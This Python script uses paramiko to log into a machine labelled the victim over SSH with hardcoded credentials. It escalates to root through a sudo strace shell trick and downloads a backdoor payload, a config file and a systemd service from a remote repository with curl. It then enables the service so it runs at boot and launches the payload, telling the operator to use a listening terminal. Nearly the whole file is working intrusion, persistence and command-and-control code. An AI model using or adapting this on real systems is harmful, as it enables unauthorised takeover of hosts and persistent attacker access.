import time

import paramiko

import config

target_ip = config.VICTIM_IP
port = 22
username = "user"
password = "hill"
repo_path = config.REPO_URL

# Initialize the SSH for the victim machine
victim_machine = paramiko.SSHClient()

# Automatically add the server's host key 
victim_machine.set_missing_host_key_policy(paramiko.AutoAddPolicy())

try:
    victim_machine.connect(target_ip, port=port, username=username, password=password)
    shell_channel = victim_machine.invoke_shell()

    print("Connected to host")

    time.sleep(1)
    if shell_channel.recv_ready():
        shell_channel.recv(65535)

    # perform root escalation
    shell_channel.send(b"sudo /bin/strace -o /dev/null /bin/bash -p\n")
    time.sleep(1)

    shell_channel.send(b"sudo /bin/strace -o /dev/null /bin/bash -p\n")

    # get backdoor
    backdoor_link = f"{repo_path}/main/outgoing.py\n"
    shell_channel.send((f"curl -o payload.py {backdoor_link}").encode())
    time.sleep(1)

    # get config
    config_link = f"{repo_path}/main/config.py\n"
    shell_channel.send((f"curl -O {config_link}").encode())
    time.sleep(1)

    service_link = f"{repo_path}/main/c2.service\n"
    shell_channel.send((f"sudo curl -fsSL -o /etc/systemd/system/script.service {service_link}").encode())
    time.sleep(1)

    # add victim connection to run on boot
    shell_channel.send(b"sudo systemctl daemon-reload\n")
    shell_channel.send(b"sudo systemctl enable script.service\n")

    time.sleep(2)
    # run payload
    shell_channel.send(b"sudo systemctl start script.service\n")
    shell_channel.send(b"journalctl -u script --no-pager\n")

    time.sleep(1)
    shell_channel.send(b"python payload.py")

    print("Payload has run, use the listening terminal to access host. Ending start script.")
    time.sleep(3)

finally:
    # close the connection
    shell_channel.close()
    victim_machine.close()
